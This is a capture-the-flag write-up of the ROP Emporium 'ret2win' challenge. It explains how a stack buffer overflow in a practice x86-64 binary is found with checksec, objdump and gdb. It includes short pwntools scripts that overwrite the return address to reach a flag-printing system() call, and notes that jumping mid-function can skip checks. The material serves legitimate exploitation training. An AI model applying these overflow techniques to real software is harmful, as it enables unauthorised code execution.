# Writeup: ROP Emporium - ret2win (x86-64)

## Overview

**Challenge**: ret2win  
**Architecture**: x86-64  
**Source**: [ROP Emporium](https://ropemporium.com/challenge/ret2win.html)

### Objective

This is the first challenge in the ROP Emporium series. The goal is simple:
1. Overflow a buffer to control the return address on the stack
2. Redirect execution to the `ret2win()` function
3. Read the contents of `flag.txt`

This challenge introduces the fundamental concept of ROP: overwriting a saved return address to redirect program execution.

## Initial Analysis

### Binary Behavior

Running the program shows a simple input prompt:

```console
$ ./ret2win
ret2win by ROP Emporium
x86_64

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> test
Thank you!

$ ./ret2win
ret2win by ROP Emporium
x86_64

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Thank you!
Segmentation fault
```

The program clearly hints at a buffer overflow vulnerability.

**Buffer offset**: The program mentions a 32-byte stack buffer but accepts 56 bytes of input. We need 40 bytes (32-byte buffer + 8-byte saved RBP) to reach the return address.

### Security Features

Let's verify the binary's security features:

```bash
$ checksec --file=ret2win
RELRO           STACK CANARY      NX            PIE             
Partial RELRO   No canary found   NX enabled    No PIE          
```

### Finding the Target Function

Using `nm` to list symbols:

```bash
$ nm ret2win | grep ' t '
0000000000400697 t pwnme
0000000000400756 t ret2win
0000000000400746 t usefulGadgets
```

The `ret2win` function exists at address `0x400756`.

Let's verify what it does using a disassembler:

```console
$ objdump -d ret2win -M intel | grep -A 15 "<ret2win>:"
0000000000400756 <ret2win>:
  400756:   55                      push   rbp
  400757:   48 89 e5                mov    rbp,rsp
  40075a:   bf 26 09 40 00          mov    edi,0x400926
  40075f:   e8 ec fd ff ff          call   400550 <puts@plt>
  400764:   bf 43 09 40 00          mov    edi,0x400943
  400769:   e8 f2 fd ff ff          call   400560 <system@plt>
  40076e:   90                      nop
  40076f:   5d                      pop    rbp
  400770:   c3                      ret
```

Perfect! The function:
1. Calls `puts()` to print a message at `0x40075f`
2. Calls `system()` with a command string at `0x400769`

Let's check what that command string is:

```bash
$ strings -a -t x ret2win | grep "/bin/cat"
    943 /bin/cat flag.txt
```

The `ret2win()` function will execute `/bin/cat flag.txt` for us!

## Finding the Buffer Offset

### Using Pattern Matching

We can determine the exact offset using pattern matching tools:

```console
$ gdb ./ret2win
gdb-peda$ pattern create 60
'AAA%AAsAABAA$AAnAACAA-AA(AADAA;AA)AAEAAaAA0AAFAAbAA1AAGAAcAA2AAH'

gdb-peda$ r
> AAA%AAsAABAA$AAnAACAA-AA(AADAA;AA)AAEAAaAA0AAFAAbAA1AAGAAcAA2AAH

gdb-peda$ pattern offset $rsp
40
```

Confirmed: the offset to the return address is **40 bytes**.

---

## Attack Strategy

The exploit is straightforward:

1. Send 40 bytes of padding to fill the buffer and saved RBP
2. Overwrite the saved return address with an address inside `ret2win()`
3. When `pwnme()` returns, it will jump to our target address
4. The code executes `/bin/cat flag.txt`

### An Interesting Optimization

Instead of jumping to the start of `ret2win()` at `0x400756`, we can jump directly to `0x400764`, which is the instruction right before the `system()` call:

```asm
0x400764:   bf 43 09 40 00          mov    edi,0x400943
0x400769:   e8 f2 fd ff ff          call   400560 <system@plt>
```

This skips:
- The function prologue (`push rbp; mov rbp, rsp`)
- The first `puts()` call that just prints a message

By jumping to `0x400764`, we go straight to setting up the argument for `system()` and calling it.

### Stack Layout

Before overflow:
```
[Buffer: 32 bytes][Saved RBP: 8 bytes][Return Address: 8 bytes]
```

After overflow (repeating the address 6 times = 48 bytes):
```
[addr][addr][addr][addr][addr][addr]
 └─────────40 bytes────────┘└─8 bytes┘
      (padding)              (ret addr)
```

Why 6 repetitions? 6 × 8 bytes = 48 bytes total, which covers the 40 bytes of padding plus the 8-byte return address.

## Final Exploit

### Python Script (Using pwntools)

```python
#!/usr/bin/env python3
import pwn
import sys

# Jump directly to the system() call inside ret2win
# This skips the function prologue and puts() call
sys.stdout.buffer.write(
    6 * pwn.p64(0x400764)
)
```

This elegant solution:
- Fills the 32-byte buffer with addresses
- Overwrites the saved RBP with an address
- Overwrites the return address with `0x400764`
- The extra addresses don't matter since execution won't reach them

### Alternative: Traditional Approach

If you prefer the traditional padding + return address approach:

```python
#!/usr/bin/env python3
import pwn
import sys

# Jump to the start of ret2win function
ret2win_addr = pwn.p64(0x0000000000400756)

payload = (
    b"A" * 40           # Padding to reach return address
    + ret2win_addr      # Overwrite return address
)

sys.stdout.buffer.write(payload)
```

Both approaches work, but repeating the address is more concise.

## Execution

```console
$ python3 exploit.py | ./ret2win
ret2win by ROP Emporium
x86_64

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> Thank you!
ROPE{a_placeholder_32byte_flag!}
```

Success! The flag is printed without the extra "Well done!" message because we jumped directly to the `system()` call.

## Key Concepts

### Return-Oriented Programming (ROP)

This challenge demonstrates the most basic form of ROP:
- We don't control the code itself (NX is enabled)
- We control the return address on the stack
- We redirect execution to existing code in the binary

### Why Does This Work?

When a function returns:
1. The `ret` instruction pops the return address from the stack into `RIP`
2. Execution continues at the address in `RIP`
3. By overwriting the saved return address, we control where execution goes

### Little Endian

x86-64 uses little-endian byte order. The address `0x400764` is written in memory as:
```
64 07 40 00 00 00 00 00
```

This is why we use `pwn.p64()` which handles the conversion automatically.

### Jumping Mid-Function

This exploit demonstrates an important technique: **jumping into the middle of functions**. Instead of calling the function from its entry point, we can jump to any instruction within it. This is useful for:
- Skipping function prologues and unnecessary code
- Avoiding checks or conditionals
- Creating custom execution paths
- Building more efficient ROP chains

In this case, jumping to `0x400764` saves us from dealing with the stack frame setup and the first `puts()` call.

## References

- [ROP Emporium - ret2win](https://ropemporium.com/challenge/ret2win.html)
- [Return-Oriented Programming on Wikipedia](https://en.wikipedia.org/wiki/Return-oriented_programming)
- [pwntools Documentation](https://docs.pwntools.com/)
